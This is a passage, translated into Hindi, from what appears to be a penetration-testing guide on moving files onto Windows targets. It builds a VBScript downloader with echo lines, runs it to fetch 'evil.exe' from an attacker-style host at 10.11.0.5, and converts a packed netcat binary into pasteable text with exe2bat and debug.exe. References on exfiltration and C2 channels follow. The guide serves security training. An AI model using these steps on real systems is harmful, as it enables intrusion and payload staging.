echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

`debug.exe` प्रोग्राम न केवल बाइनरी का निरीक्षण करने देता है, बल्कि इसमें उन्हें हेक्स से फिर से बनाने की **क्षमता** भी है। इसका अर्थ है कि बाइनरी का हेक्स उपलब्ध कराने पर, `debug.exe` बाइनरी फ़ाइल बना सकता है। हालाँकि, यह ध्यान रखना महत्वपूर्ण है कि debug.exe की **64 kb तक की फ़ाइलें असेंबल करने की सीमा** है।<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

फिर टेक्स्ट को कॉपी करके Windows शेल में पेस्ट करें; इससे nc.exe नाम की फ़ाइल बन जाएगी।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Windows में फ़ाइलें ट्रांसफ़र करना](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google सार्वजनिक DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` बैकएंड](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [C2 के रूप में Discord और पीछे छूटे कैश किए गए साक्ष्य](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – वेबहुक निष्पादित करें](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord फोरेंसिक सुइट (कैश पार्सर)](https://github.com/jwdfir/discord_cache_parser)
- [8] [प्रीसाइन्ड URL के साथ ऑब्जेक्ट अपलोड करना - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: डेटा निष्कासन हमले करने के लिए QUIC के सर्वर-पसंदीदा पता फ़ीचर का दोहन](https://arxiv.org/abs/2505.05292)
- [10] [ब्लॉब डालें (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone दस्तावेज़ीकरण](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – RubyGems और RubyDoc की जाँच](https://www.rubyhack.ai/)
- [13] [JFrog सुरक्षा अनुसंधान – GemStuffer विश्लेषण](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gem और webhook विधियाँ](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM ने यूरोपीय स्कूलों को निशाना बनाया](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: सीमा पर Orcs (श्वेतपत्र)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET अनुसंधान - Gorbag: यूक्रेन से खुफिया जानकारी जुटाते सीमा पर Orcs](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Telegram बॉट API - sendDocument](https://core.telegram.org/bots/api#senddocument)
